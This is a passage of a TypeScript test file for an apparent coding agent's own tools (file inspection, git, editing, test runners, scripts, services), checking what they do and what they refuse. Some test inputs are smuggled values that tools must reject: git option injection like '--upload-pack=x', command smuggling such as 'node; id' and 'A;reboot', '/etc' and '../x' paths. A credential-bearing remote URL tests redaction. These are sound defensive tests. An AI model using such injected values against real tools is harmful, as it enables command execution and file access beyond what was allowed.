/** Auto Pilot's own tools: what each does on a real agent, what they refuse, and what Claude is told of them. */
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { dirname, join, posix } from "node:path";
import { describe, expect, it } from "vitest";
import { AUDITORS, auditorPrompt, gateContext } from "../src/runner/auditors.js";
import { changeEvents } from "../src/runner/change-event.js";
import { resultSummary, systemPrompt, toolSummary } from "../src/runner/claude.js";
import type { StepContext } from "../src/runner/executor.js";
import { asList, commandOf, equivalent, outsideRequests, ownToolNames, scriptCommand, type OwnToolOptions } from "../src/runner/own-tools.js";
import { makeCanUseTool } from "../src/runner/permissions.js";
import { moduleWord, readTests, skippedTests } from "../src/runner/project-commands.js";
import { globRe, ProjectMap, testCommand, testStarts } from "../src/runner/project-map.js";
import { RunState, remoteName, remoteTools } from "../src/runner/remote-tools.js";
import { ownWords, REWORDED, toolRule, type OwnTool } from "../src/runner/tool-texts.js";
import { timingOf } from "../src/step-timing.js";
import { agentBuilt, localMachine } from "./agent.js";

const ALL = ["Read", "Write", "Edit", "Glob", "Grep", "Bash"];
const sh = (cwd: string, ...args: string[]) => execFileSync(args[0]!, args.slice(1), { cwd, encoding: "utf8" });

function setup(files: Record<string, string> = {}, over: Partial<StepContext> = {}, opts: OwnToolOptions = {}, names = ALL) {
  const ws = realpathSync(mkdtempSync(join(tmpdir(), "ap-own-")));
  const put = (f: string, t: string) => (mkdirSync(dirname(join(ws, f)), { recursive: true }), writeFileSync(join(ws, f), t));
  for (const [f, t] of Object.entries(files)) put(f, t);
  const log: string[] = [];
  const ctx = {
    step: { stepId: "s", attempt: 1, projectId: "p", type: "implement_task", input: {}, limits: { maxTurns: 5, timeoutSec: 60 } },
    machine: localMachine([ws]), path: posix, cwd: ws, signal: new AbortController().signal, follow: true, codeSearch: true, ownTools: "guide",
    emit: (k: string, t: string) => log.push(`${k} ${t}`), askQuestions: async () => ({ answers: {} }), askPermission: async () => false, ...over,
  } as StepContext;
  const state = new RunState(ws);
  const { own } = remoteTools(ctx, state, names, opts);
  const call = async (name: OwnTool, args: Record<string, unknown>) => {
    const r = (await (own![name] as any).handler(args, {})) as { content: { type: string; text?: string }[]; isError?: boolean };
    return { text: r.content.map((c) => c.text ?? `[${c.type}]`).join(""), isError: r.isError === true };
  };
  return { ws, ctx, state, call, put, log, own: own! };
}
function repo(ws: string) {
  sh(ws, "git", "init", "-q", "-b", "main");
  sh(ws, "git", "add", "-A");
  sh(ws, "git", "-c", "user.name=a", "-c", "user.email=a@b", "commit", "-qm", "primeiro");
}

describe.skipIf(!agentBuilt())("own tools on the machine", () => {
  it("inspect answers names, text, files and folders in one call", async () => {
    const { call } = setup({ "app/trip.py": "class Trip:\n    def close(self):\n        return 'viagem encerrada'\n", "docs/a.md": "1\n2\n3\n4\n" });
    const r = await call("inspect", {
      queries: [{ symbol: "Trip.close" }, { text: "viagem encerrada", in: "app" }, { file: "docs/a.md", lines: "2-3" }, { folder: "." }, { folder: ".", files: "**/*.md" }, { text: "nada disso" }, { file: "não-existe" }],
    });
    expect(r.isError).toBe(false);
    expect(r.text).toMatch(/## symbol Trip\.close\n[\s\S]*def close/);
    expect(r.text).toMatch(/## text "viagem encerrada" in app\n.*trip\.py.*3/);
    expect(r.text).toMatch(/## file docs\/a\.md 2-3\n {5}2\t2\n {5}3\t3/);
    expect(r.text).toMatch(/## folder \.\napp\/\ndocs\//);
    expect(r.text).toContain('Nothing found for "nada disso".');
    expect(r.text).toMatch(/## file não-existe\n.*no such file/);
    expect((await call("inspect", { queries: [{ file: "a", text: "b" }] })).text).toMatch(/exactly one/);
  });

  it("says whether something is there, which is an answer and not a failure", async () => {
    const { call } = setup({ "a.txt": "x\n", "CHANGELOG.md": "y\n" });
    expect(await call("inspect", { queries: [{ folder: "node_modules" }] })).toEqual({ isError: false, text: "There is no node_modules." });
    expect((await call("inspect", { queries: [{ folder: "a.txt" }, { folder: ".", files: "CHANGELOG*" }] })).text).toMatch(/a\.txt is a file\.[\s\S]*CHANGELOG\.md/);
    const ls = await call("bash", { command: "echo a; ls -d falta 2>&1", reason: "x" });
    expect(ls.isError).toBe(false);
    expect(ls.text).toMatch(/falta[\s\S]*\(saída [12]\)$/);
    expect((await call("bash", { command: "cat falta", reason: "x" })).isError).toBe(true);
  });

  it("run_check tells which install worked, unless it changed the project", async () => {
    const seen: string[] = [];
    const { ws, call } = setup({ ".gitignore": "deps/\n", lock: "1\n" }, {}, { installed: (c) => seen.push(c) });
    repo(ws);
    const install = (command: string) => call("run_check", { checks: ["install"], command });
    await install("mkdir -p deps && cp lock deps/");
    await install("echo 2 >> lock");
    await install("exit 3");
    expect(seen).toEqual(["mkdir -p deps && cp lock deps/"]);
  });

  it("inspect finds a name without the code index", async () => {
    const { call } = setup({ "a.rb": "def close\nend\n" }, { codeSearch: false });
    expect((await call("inspect", { queries: [{ symbol: "Trip.close" }] })).text).toContain("def close");
    expect((await call("inspect", { queries: [{ symbol: "outro" }] })).text).toBe("Nothing found for outro.");
  });

  it("git reads the repository, and nothing gets in as an option", async () => {
    const { ws, call, put } = setup({ "a.txt": "um\n" });
    repo(ws);
    sh(ws, "git", "remote", "add", "origin", "https://eu:segredo@example.com/x.git");
    put("a.txt", "dois\n");
    const r = await call("git", { operations: [{ op: "status" }, { op: "log" }, { op: "diff" }, { op: "diff", stat: true }, { op: "show", ref: "HEAD", paths: ["a.txt"] }, { op: "blame", paths: ["a.txt"], lines: "1-1" }, { op: "branches" }, { op: "remotes" }] });
    expect(r.text).toMatch(/## status\n## main\n M a\.txt/);
    expect(r.text).toMatch(/## log\n\w+ \d{4}-\d\d-\d\d a: primeiro/);
    expect(r.text).toContain("-um\n+dois");
    expect(r.text).toMatch(/a\.txt \| 2 \+-/);
    expect(r.text).toMatch(/## show HEAD a\.txt\num/);
    expect(r.text).toContain("https://example.com/x.git");
    expect(r.text).not.toContain("segredo");
    for (const ref of ["--output=/tmp/x", "-O", "a b"]) expect((await call("git", { operations: [{ op: "diff", ref }] })).isError).toBe(true);
    expect((await call("git", { operations: [{ op: "diff", paths: ["../x"] }] })).text).toMatch(/inside the project/);
  });

  it("git restore takes files from another branch, only in a copy of the run's own", async () => {
    const { ws, ctx, state, call, put, own } = setup({ "a.txt": "um\n", "b.txt": "um\n", "t/x.test.js": "um\n", "some.txt": "um\n" });
    const ops = (o: any) => o.git.inputSchema.operations.element.shape.op.options;
    expect(ops(own)).toContain("fetch");
    expect(ops(own)).not.toContain("restore"); // the person's own checkout
    repo(ws);
    sh(ws, "git", "branch", "release/R1");
    for (const f of ["a.txt", "b.txt", "t/x.test.js", "novo.txt"]) put(f, "dois\n");
    sh(ws, "git", "rm", "-q", "some.txt");
    sh(ws, "git", "add", "-A");
    sh(ws, "git", "-c", "user.name=a", "-c", "user.email=a@b", "commit", "-qm", "segundo");
    put("a.txt", "não commitado\n");
    put("solto.txt", "meu\n");
    state.checkout = "/outra/pasta";
    const mine = remoteTools(ctx, state, ALL).own!;
    expect(ops(mine)).toContain("restore");
    // A reviewer reads: nothing here changes a file.
    expect(ops(remoteTools(ctx, state, ["Read", "Bash"]).own!)).not.toContain("restore");
    expect(ops(remoteTools(ctx, state, ["Read"]).own!)).not.toContain("fetch");
    const git = async (o: object) => { const r = await (mine.git as any).handler({ operations: [{ op: "restore", ...o }] }, {}); return { text: r.content.map((c: any) => c.text).join(""), isError: !!r.isError }; };
    expect((await git({ ref: "release/R1", paths: ["."], except: ["t/x.test.js"] })).text.split("\n").sort()).toEqual(["As in release/R1: a.txt", "As in release/R1: b.txt", "Brought back: some.txt", "Deleted (not in release/R1): novo.txt"]);
    const at = (f: string) => existsSync(join(ws, f)) && readFileSync(join(ws, f), "utf8");
    expect([at("a.txt"), at("b.txt"), at("some.txt"), at("novo.txt"), at("t/x.test.js"), at("solto.txt")]).toEqual(["um\n", "um\n", "um\n", false, "dois\n", "meu\n"]);
    expect((await git({ paths: ["b.txt"] })).text).toBe("As in HEAD: b.txt");
    expect((await git({ paths: ["b.txt"] })).text).toMatch(/Nothing to do/);
    for (const bad of [{ ref: "release/R1" }, { ref: "a..b", paths: ["."] }, { paths: ["../x"] }, { ref: "nao-existe", paths: ["."] }, { ref: "--staged", paths: ["."] }]) expect((await git(bad)).isError, JSON.stringify(bad)).toBe(true);
    expect((await call("git", { operations: [{ op: "status" }] })).text).toContain("solto.txt");
  });

  it("git fetch brings from the repository's own remotes only", async () => {
    const from = setup({ "a.txt": "um\n" });
    repo(from.ws);
    const { ws, call } = setup({ "b.txt": "um\n" });
    repo(ws);
    expect((await call("git", { operations: [{ op: "fetch" }] })).text).toMatch(/no remote/);
    sh(ws, "git", "remote", "add", "origin", from.ws);
    sh(from.ws, "git", "tag", "v1");
    expect((await call("git", { operations: [{ op: "fetch" }] })).text).toMatch(/v1/);
    expect(sh(ws, "git", "tag")).toBe("v1\n");
    expect((await call("git", { operations: [{ op: "fetch", ref: "origin" }] })).text).toBe("Nothing new in origin.");
    expect((await call("git", { operations: [{ op: "fetch", ref: from.ws.slice(1) }] })).text).toMatch(/Not a remote/);
  });

  it("git remote_refs asks the remote where its branches and tags are, and changes nothing", async () => {
    const from = setup({ "a.txt": "um\n" });
    repo(from.ws);
    sh(from.ws, "git", "tag", "v1");
    sh(from.ws, "git", "tag", "w2");
    const { ws, call } = setup({ "b.txt": "um\n" });
    repo(ws);
    const git = async (o: object) => (await call("git", { operations: [{ op: "remote_refs", ...o }] })).text;
    expect(await git({})).toMatch(/no remote/);
    sh(ws, "git", "remote", "add", "origin", from.ws);
    expect(await git({ match: ["main"] })).toMatch(/^[0-9a-f]{40}\trefs\/heads\/main$/);
    expect(await git({ match: ["v*"] })).toMatch(/refs\/tags\/v1$/);
    expect(await git({ match: ["nada"] })).toBe("Nothing in origin matches.");
    expect(await git({ match: ["--upload-pack=x"] })).toMatch(/Not a branch/);
    expect(await git({ ref: "https://x/y.git" })).toMatch(/Not a remote/);
    expect(sh(ws, "git", "tag")).toBe("");
  });

  it("edit applies a list whole or not at all, and shows the changed lines", async () => {
    const { ws, call } = setup({ "a.py": "x = 1\ny = 2\n", "b.py": "x = 1\n", "velho/c.py": "c\n" });
    const at = (f: string) => readFileSync(join(ws, f), "utf8");
    const ok = await call("edit", {
      changes: [
        { action: "replace", path: "a.py", old_text: "x = 1", new_text: "x = 10" },
        { action: "replace", path: "b.py", old_text: "x", new_text: "z", all: true },
        { action: "create", path: "novo/d.py", content: "d\n" },
        { action: "move", path: "velho/c.py", to: "novo/c.py" },
      ],
    });
    expect(ok.text).toContain("Edited a.py\n     1\tx = 10\n     2\ty = 2");
    expect(ok.text).toContain("Created novo/d.py\nMoved velho/c.py to novo/c.py");
    expect([at("a.py"), at("b.py"), at("novo/d.py"), at("novo/c.py")]).toEqual(["x = 10\ny = 2\n", "z = 1\n", "d\n", "c\n"]);
    const bad = await call("edit", { changes: [{ action: "delete", path: "b.py" }, { action: "replace", path: "a.py", old_text: "x = 11", new_text: "" }] });
    expect(bad.isError).toBe(true);
    expect(bad.text).toMatch(/change 2 of 2[\s\S]*Closest, lines 1-1:\nx = 10[\s\S]*Nothing was changed/);
    expect(existsSync(join(ws, "b.py"))).toBe(true);
    // Overwriting needs the file seen first; what this run wrote whole counts as seen.
    expect((await call("edit", { changes: [{ action: "overwrite", path: "a.py", content: "" }] })).text).toMatch(/not seen a\.py/);
    await call("inspect", { queries: [{ file: "a.py" }] });
    expect((await call("edit", { changes: [{ action: "overwrite", path: "a.py", content: "a\n" }, { action: "overwrite", path: "novo/d.py", content: "D\n" }] })).isError).toBe(false);
    expect((await call("edit", { changes: [{ action: "replace", path: "a.py" }] })).text).toMatch(/lacks old_text or new_text/);
  });

  it("run_tests picks the tests of what changed, and says what failed", async () => {
    // Stands for pytest: runs the files it is given, and fails the ones that say so.
    const fake = `#!/bin/sh\nf=0; p=0\nfor a in "$@"; do case "$a" in *.py) if grep -q quebra "$a"; then f=$((f+1)); echo "FAILED $a::test_x - assert 1 == 2"; else p=$((p+1)); fi;; esac; done\necho "=== $f failed, $p passed in 0.1s ==="\n[ $f = 0 ]\n`;
    const files = { "bin/pytest": fake, "app/trip.py": "a = 1\n", "app/other.py": "b\n", "tests/test_trip.py": "from app import trip\n", "tests/test_other.py": "from app import other\n" };
    const { ws, call, put, own } = setup(files, {}, {
      commands: { test: "bin/pytest tests" }, testScopes: ["changed", "paths"],
      map: ProjectMap.parse({ code: ["**/*.py"], tests: [{ files: ["tests/e2e/**"], slow: true, command: "bin/pytest --e2e {files}" }, { files: ["tests/**/test_*.py"], command: "bin/pytest {files}" }] }),
    });
    sh(ws, "chmod", "+x", "bin/pytest");
    repo(ws);
    expect((await call("run_tests", { scope: "changed" })).text).toMatch(/No code changed/);
    put("app/trip.py", "a = 2\n");
    const ok = await call("run_tests", { scope: "changed" });
    expect(ok.text).toMatch(/^Passed: 1 passed\. Command: bin\/pytest tests\/test_trip\.py\nExit code 0, \d+ s, finished 20\d\d-\S+Z\. Whole output: \S+\.log \(search it with inspect\)\.$/);
    put("tests/test_new.py", "quebra\n");
    const bad = await call("run_tests", { scope: "changed" });
    expect(bad.isError).toBe(false); // a result, not an error of the tool
    expect(bad.text).toMatch(/^Failed: 1 failed, 1 passed\. .*\nExit code 1, .*\n\n- tests\/test_new\.py::test_x: assert 1 == 2/);
    expect((await call("run_tests", { scope: "paths", paths: ["tests/test_other.py"] })).text).toMatch(/^Passed: 1 passed/);
    // The whole suite is not offered to a task, by the scope or by the command.
    expect((own.run_tests as any).inputSchema.scope.safeParse("all").success).toBe(false);
    expect((await call("run_tests", { scope: "paths", command: "bin/pytest tests" })).text).toMatch(/whole suite/);
    expect((await call("run_tests", { scope: "paths", command: "PORT=1 bin/pytest tests --milestone" })).text).toMatch(/the gate runs it/);
    expect((await call("run_tests", { scope: "paths", command: "bin/pytest tests -k trip" })).text).toMatch(/Command: /);
    // A slow test that only names what changed is left for the gate; one that was changed here runs.
    put("tests/e2e/test_flow.py", "from app import trip\n");
    repo(ws);
    put("app/trip.py", "a = 3\n");
    expect((await call("run_tests", { scope: "changed" })).text).toMatch(/Command: bin\/pytest tests\/test_trip\.py\n/);
    put("tests/e2e/test_flow.py", "from app import trip # 2\n");
    expect((await call("run_tests", { scope: "changed" })).text).toMatch(/Command: bin\/pytest --e2e tests\/e2e\/test_flow\.py && bin\/pytest tests\/test_trip\.py/);
  });

  it("run_script points to the tool that covers it, and refuses only when strict", async () => {
    const files = { "a.txt": "oi\n", "test-all.sh": "echo suite\n" };
    const o = { commands: { test: "./test-all.sh" } };
    const guide = setup(files, {}, o);
    expect((await guide.call("run_script", { purpose: "x", language: "sh", code: "cat a.txt" })).text).toMatch(/^\(next time: inspect with \{.*\)\noi\n/);
    const strict = setup(files, { ownTools: "strict" }, o);
    expect((await strict.call("run_script", { purpose: "x", language: "sh", code: "cat a.txt" })).text).toMatch(/^\(next time: inspect with \{.*\)\noi\n/);
    expect((await strict.call("run_script", { purpose: "x", file: "test-all.sh" })).text).toMatch(/run_tests covers this/);
    // More than one call can say: it runs, with the tool to prefer.
    expect((await strict.call("run_script", { purpose: "x", language: "sh", code: "for f in a.txt; do cat $f; done" })).text).toBe("(next time: inspect)\noi\n");
    // Code that computes is what run_script is for.
    expect((await strict.call("run_script", { purpose: "x", language: "sh", code: "echo $((2+2)) | awk '{print $1*2}'" })).text).toBe("8\n");
  });

  it("run_tests sets the run up and reports it whole, so nothing is left to do by hand", async () => {
    const script = `#!/bin/sh\necho "porta $PORT modo [$MODE] em $DIR"\nprintf '\\033[33m ↓ src/a.test.ts > espera a rede [sem rede]\\033[0m\\n'\necho "verdict=ok" > "$RESULT"\necho "      Tests  1 skipped | 3 passed (4)"\n`;
    const { ws, call } = setup({ "scripts/test-all.sh": script, "velho.txt": "de antes\n" });
    process.env.MODE = "v3";
    const r = await call("run_tests", { scope: "all", command: "sh scripts/test-all.sh", env: { PORT: "89 17", RESULT: "r.txt", MODE: null, DIR: "~/a b" }, result_file: "r.txt" });
    delete process.env.MODE;
    expect(r.text).toMatch(/^Passed: 3 passed, 1 skipped\.[\s\S]*Exit code 0, \d+ s, finished[\s\S]*r\.txt:\nverdict=ok\n\nSkipped:\n- ↓ src\/a\.test\.ts > espera a rede \[sem rede\]$/);
    const log = /Whole output: (\S+)/.exec(r.text)![1]!;
    expect(readFileSync(log, "utf8")).toContain(`porta 89 17 modo [] em ${process.env.HOME}/a b`);
    expect((await call("inspect", { queries: [{ text: "porta", in: log }] })).text).toContain("porta 89 17");
    // A file from before says nothing about this run.
    expect((await call("run_tests", { scope: "all", command: "true", result_file: "velho.txt" })).text).toContain("velho.txt: this run did not write it.");
    expect((await call("run_tests", { scope: "all", command: "true", env: { "A;reboot": "1" } })).text).toMatch(/Not a variable name/);
    expect(existsSync(join(ws, "r.txt"))).toBe(true);
  });

  it("run_tests that went on in the background is told whole when it ends", async () => {
    const real = localMachine([realpathSync(tmpdir())]);
    const machine = { ...real, call: (op: string, args: any, x: any) => real.call(op as never, (args.idleMs ? { ...args, idleMs: 300 } : args) as never, x) } as StepContext["machine"];
    const { call } = setup({ "t.sh": 'echo "SKIPPED [1] a.py:3: sem banco"\nsleep 1.2\necho "=== 5 passed, 1 skipped in 3s ==="\necho ok > r.txt\n' }, { machine });
    const first = await call("run_tests", { scope: "all", command: "sh t.sh", result_file: "r.txt" });
    const job = /o comando continua como (\w+)/.exec(first.text)![1]!;
    let r = first;
    while (!/^terminou/.test(r.text)) r = await call("process", { action: "wait", job_id: job });
    expect(r.text).toMatch(/^terminou \(saída 0\)\nPassed: 5 passed, 1 skipped\.[\s\S]*r\.txt:\nok\n\nSkipped:\n- SKIPPED \[1\] a\.py:3: sem banco$/);
    expect(readFileSync(/Whole output: (\S+)/.exec(r.text)![1]!, "utf8")).toMatch(/SKIPPED[\s\S]*5 passed/);
  });

  it("run_tests finds the skipped tests in the middle of a long output", async () => {
    const { call } = setup({ "t.sh": 'seq 1 60000\necho "SKIPPED [1] tests/a.py:3: sem banco"\nseq 1 60000\necho "=== 5 passed, 1 skipped in 3s ==="\n' });
    const r = await call("run_tests", { scope: "all", command: "sh t.sh" });
    expect(r.text).toMatch(/^Passed: 5 passed, 1 skipped\.[\s\S]*Skipped:\n- SKIPPED \[1\] tests\/a\.py:3: sem banco$/);
    expect(readFileSync(/Whole output: (\S+)/.exec(r.text)![1]!, "utf8").length).toBeGreaterThan(600_000);
  });

  it("run_check runs the project's own checks, and says which it does not know", async () => {
    const { call } = setup({ Makefile: "lint:\n\t@echo ruim.py:3 erro; exit 1\nbuild:\n\t@echo ok\n" }, {}, { commands: { build: "make build" }, map: ProjectMap.parse({ lint: "make lint" }) });
    const r = await call("run_check", { checks: ["lint", "build", "types"] });
    expect(r.text).toMatch(/build: passed \(make build\)[\s\S]*types: how this project does it is not known[\s\S]*lint: failed with 2 \(make lint\)\n[\s\S]*ruim\.py:3 erro/);
    expect((await call("run_check", { checks: ["types"], command: "true" })).text).toBe("types: passed (true)");
  });

  it("run_check runs a check of the project's own, with its variables", async () => {
    const { ws, call } = setup({ "scripts/check-pins.sh": 'echo "pins de $FONTE ${ZERADA-limpa}"; [ -n "$FONTE" ]\n' }, {}, { commands: { test: "./scripts/test-all.sh" } });
    const c = "sh scripts/check-pins.sh";
    expect((await call("run_check", { command: c, env: { FONTE: "~/a b", ZERADA: null } })).text).toBe(`passed (${c})\npins de ${process.env.HOME}/a b limpa`);
    expect((await call("run_check", { command: c })).text).toMatch(/^failed with 1 [\s\S]*pins de/);
    expect((await call("run_check", { command: "./scripts/test-all.sh --rapido" })).text).toMatch(/use run_tests/);
    expect((await call("run_check", {})).isError).toBe(true);
    expect((await call("run_check", { command: c, env: { "A B": "1" } })).text).toMatch(/Not a variable name/);
    expect((await call("run_check", { command: c, checks: ["lint", "build"] })).isError).toBe(true);
    expect(existsSync(join(ws, "scripts"))).toBe(true);
  });

  it("git reads another repository, and changes nothing there", async () => {
    const other = setup({ "b.txt": "um\n", "sub/c.txt": "x\n" });
    repo(other.ws);
    other.put("b.txt", "dois\n");
    const { ws, state, ctx } = setup({ "a.txt": "x\n" });
    ctx.machine = localMachine([ws, other.ws]);
    const mine = remoteTools(ctx, state, ALL).own!;
    const git = async (o: object) => { const r = await (mine.git as any).handler({ operations: [o] }, {}); return { text: r.content.map((c: any) => c.text).join(""), isError: !!r.isError }; };
    expect((await git({ op: "status", repo: other.ws })).text).toMatch(/## main\n M b\.txt/);
    expect((await git({ op: "log", ref: "main", limit: 1, repo: other.ws })).text).toMatch(new RegExp(`^${sh(other.ws, "git", "rev-parse", "main").trim()} `));
    expect((await git({ op: "diff", paths: ["b.txt"], repo: `../${other.ws.split("/").pop()}` })).text).toContain("+dois");
    sh(other.ws, "git", "remote", "add", "origin", other.ws);
    expect((await git({ op: "fetch", repo: other.ws })).isError).toBe(false);
    for (const bad of [{ op: "restore", paths: ["."], repo: other.ws }, { op: "diff", paths: ["../x"], repo: other.ws }, { op: "status", repo: "/etc" }, { op: "status", repo: "~/nao-existe" }]) expect((await git(bad)).isError, JSON.stringify(bad)).toBe(true);
    expect(readFileSync(join(other.ws, "b.txt"), "utf8")).toBe("dois\n");
  });

  it("process says what is on the machine", async () => {
    const { call } = setup();
    const up = await call("start_service", { command: "exec python3 -m http.server {port} --bind 127.0.0.1" });
    const port = Number(/127\.0\.0\.1:(\d+)/.exec(up.text)![1]);
    const r = await call("process", { action: "machine", ports: [port, 1], names: [`http.server ${port}`, `nada-${port}-aqui`], programs: ["node", "nao-existe-x"] });
    expect(r.text).toContain(`node: ${process.version} (`);
    expect(r.text).toContain("nao-existe-x: not installed.");
    expect(r.text).toMatch(new RegExp(`port ${port}: in use by python\\S* \\(pid \\d+\\)`, "i"));
    expect(r.text).toMatch(/port 1: /);
    expect(r.text).toMatch(new RegExp(`"http\\.server ${port}" \\(pid[^\\n]*\\n\\d+ `));
    expect(r.text).toContain(`"nada-${port}-aqui": no process.`);
    for (const bad of [{}, { programs: ["reboot"] }, { programs: ["node; id"] }]) expect((await call("process", { action: "machine", ...bad })).isError, JSON.stringify(bad)).toBe(true);
    await call("process", { action: "stop", job_id: /segundo plano: (\w+)/.exec(up.text)![1] });
  });

  it("start_service answers when the port opens, or with why it did not", async () => {
    const { call } = setup();
    const up = await call("start_service", { command: "exec python3 -m http.server {port} --bind 127.0.0.1" });
    const [, job, url] = /^Rodando em segundo plano: (\w+)\. Ready at (\S+)/.exec(up.text)!;
    const seen = await call("http_request", { requests: [{ url: `${url}/` }, { url: `${url}/nada` }] });
    expect(seen.text).toMatch(/GET \S+\/\n200 [\s\S]*GET \S+\/nada\n404/);
    expect((await call("start_service", { command: "true", port: Number(url!.split(":").pop()) })).text).toMatch(/in use already/);
    expect((await call("process", { action: "stop", job_id: job })).text).toBe("Parado.");
    const down = await call("start_service", { command: "echo sem banco; exit 3" });
    expect(down.isError).toBe(true);
    expect(down.text).toMatch(/ended with 3[\s\S]*sem banco/);
  });

  it("run_script runs code whatever is in it, and files of the project", async () => {
    const { call } = setup({ "s.sh": 'echo "arg $1"\n' });
    const code = "import sys\nprint('''a\nFIM\n$HOME `x`''')\nsys.exit(4)";
    const r = await call("run_script", { purpose: "Testar", code });
    expect(r.text).toBe("a\nFIM\n$HOME `x`\n\n(saída 4)");
    expect(r.isError).toBe(true);
    expect((await call("run_script", { purpose: "x", file: "s.sh", args: ["um dois"] })).text).toBe("arg um dois\n");
    expect((await call("run_script", { purpose: "x" })).isError).toBe(true);
  });

  it("bash points to the tool that covers it, and refuses only tests when strict", async () => {
    const guide = setup({ "a.txt": "oi\n" });
    const r = await guide.call("bash", { command: "cat a.txt", reason: "x" });
    expect(r.text).toBe('(next time: inspect with {"queries":[{"file":"a.txt"}]})\noi\n');
    expect(guide.log).toContain("log bash com equivalente: inspect");
    // The whole call is said once.
    expect((await guide.call("bash", { command: "cat a.txt", reason: "x" })).text).toBe("(next time: inspect)\noi\n");
    const strict = setup({ "a.txt": "oi\n" }, { ownTools: "strict" }, { commands: { test: "./all.sh" } });
    expect(await strict.call("bash", { command: "cat a.txt", reason: "x" })).toEqual({ isError: false, text: '(next time: inspect with {"queries":[{"file":"a.txt"}]})\noi\n' });
    expect(await strict.call("bash", { command: "./all.sh", reason: "x" })).toMatchObject({ isError: true, text: expect.stringMatching(/^Não executado: run_tests covers this/) });
    expect((await strict.call("bash", { command: "for i in 1 2; do echo $i; done", reason: "x" })).text).toBe("1\n2\n");
    // Taught once: the same kind of look is then refused, with its own call; one the tool does not do the same way still runs.
    expect(await strict.call("bash", { command: "grep -n oi a.txt", reason: "x" })).toEqual({ isError: true, text: 'Não executado: inspect covers this. Call inspect with: {"queries":[{"text":"oi","in":"a.txt"}]}' });
    expect(await strict.call("bash", { command: "tail -5 a.txt", reason: "x" })).toEqual({ isError: false, text: "(next time: inspect)\noi\n" });
    expect((await guide.call("bash", { command: "cat a.txt", reason: "x" })).isError).toBe(false);
  });

  it("the call given for a real search finds what the search found", async () => {
    const js = "function answerErrorsOf(x) {\n  if (node.step === 'cloud') {\n    return x.quick;\n  }\n}\nconst m = \"quick\";\n";
    const files = { "deploy/js/state.js": js, "deploy/js/other.js": js, "deploy/js/deep/a.js": "setEntry()\n", "scripts/run.sh": "x.quick\nquickly\n", "docs/a.md": "x.quick a|b\n" };
    const { ws, call } = setup(files);
    const commands = [
      String.raw`cd ${ws} && grep -rnE "answerErrorsOf|setEntry|'quick'|\"quick\"|\.quick\b" deploy/js scripts 2>/dev/null | grep -v "^deploy/js/state.js" | cut -c1-220`,
      `cd ${ws} && grep -n "function answerErrorsOf" -B2 -A2 deploy/js/state.js; grep -n "if (node.step === 'cloud') {" -B1 -A1 deploy/js/state.js`,
      "grep -rn 'answerErrorsOf\\|setEntry' deploy | sort -u",
      "grep -rnF 'a|b' .",
      "grep -rn 'a|b' docs scripts",
      "cd deploy && grep -rn quick js --include=*.js --exclude=other.js",
      "cat deploy/js/state.js | grep -n -C1 quick",
      "grep -rnw quick scripts deploy/js/state.js",
    ];
    const found = (t: string) => new Set(t.replaceAll(`${ws}/`, "").split("\n").map((l) => /(?:^|[:-])(\d+)[:-](.*)$/.exec(l)?.slice(1).join(" ")).filter(Boolean));
    for (const c of commands) {
      const e = equivalent(c, ws)!;
      expect([c, e?.tool, e?.loose]).toEqual([c, "inspect", undefined]);
      const [mine, shell] = [await call("inspect", JSON.parse(e.call)), sh(ws, "bash", "-c", c)];
      expect(shell.length, c).toBeGreaterThan(5);
      expect([c, [...found(mine.text)].sort()]).toEqual([c, [...found(shell)].sort()]);
    }
  });

  it("inspect searches many places, leaves files out, and takes text as written", async () => {
    const { call } = setup({ "a/x.js": "uma f(x) {\nfim\n", "a/old/y.js": "uma f(x) {\n", "b/z.js": "uma f(x) {\n", "c.js": "uma f(x) {\n", "d/z.js": "uma\n" });
    const names = (t: string) => [...t.matchAll(/(\w+(?:\/\w+)*\.js)[:-]\d/g)].map((x) => x[1]!.replace(/^.*ap-own-\w+\//, "")).sort();
    const ask = async (q: object) => (await call("inspect", { queries: [q] })).text;
    expect(names(await ask({ text: "f(x) {", literal: true, in: ["a", "a/old", "c.js"] })).map((n) => n.split("/").pop()).sort()).toEqual(["c.js", "x.js", "y.js"]);
    expect(await ask({ text: "uma", exclude: ["a/old", "b/", "c.js"] })).not.toMatch(/y\.js|z\.js:1:uma f|c\.js/);
    expect(await ask({ text: "uma", context: 1, exclude: ["old", "z.js", "c.js"] })).toMatch(/^\S*a\/x\.js:1:uma f\(x\) \{\n\S*a\/x\.js-2-fim$/);
    // A pattern ripgrep cannot read is looked for as it is, instead of costing a turn.
    expect(await ask({ text: "f(x) {", in: "b" })).toMatch(/^\(not a valid regular expression: searched exactly as written\)\n.*z\.js:1:/);
    expect(await ask({ text: "uma", in: ["c.js", "nada"] })).toMatch(/c\.js:1:uma[\s\S]*There is no nada\./);
    expect(await ask({ text: "nada", in: ["a", "b"] })).toBe('Nothing found for "nada" in a, b.');
  });

  it("edit changes a block told by where it starts and ends", async () => {
    const { ws, call } = setup({ "a.js": "um\n// inicio\na\nb\n// fim\ndois\n// fim\n", "w.txt": "um\r\ndois\r\ntres\r\nfim\r\n" });
    const read = (f: string) => readFileSync(join(ws, f), "utf8");
    const block = (over: object) => ({ action: "replace", path: "a.js", old_text: "// inicio", until: "// fim\n", new_text: "novo\n", ...over });
    // The changes before it in the same call count.
    const r = await call("edit", { changes: [{ action: "replace", path: "a.js", old_text: "a\nb", new_text: "c" }, block({})] });
    expect(r.text).toMatch(/Edited a\.js \(a block of 3 lines\)\n +1\tum\n +2\tnovo/);
    expect(read("a.js")).toBe("um\nnovo\ndois\n// fim\n");
    expect((await call("edit", { changes: [{ action: "replace", path: "w.txt", old_text: "dois\n", until: "tres\n", new_text: "x\ny\n" }] })).isError).toBe(false);
    expect(read("w.txt")).toBe("um\r\nx\r\ny\r\nfim\r\n");
    const same = read("a.js");
    for (const [over, says] of [[{}, /starts, is not in the file/], [{ old_text: "novo", until: "nada" }, /until is not in the file/], [{ old_text: "o", until: "fim" }, /more than once/], [{ old_text: "novo", all: true }, /both until and all/]] as const) {
      const bad = await call("edit", { changes: [{ action: "create", path: "n.js", content: "" }, block(over)] });
      expect([bad.isError, bad.text]).toEqual([true, expect.stringMatching(says)]);
    }
    expect([read("a.js"), existsSync(join(ws, "n.js"))]).toEqual([same, false]);
  });

  it("points to edit when a script changed files, whatever its language", async () => {
    const { ws, call, log } = setup({ "a.txt": "oi\n", "b.txt": "x\n" });
    repo(ws);
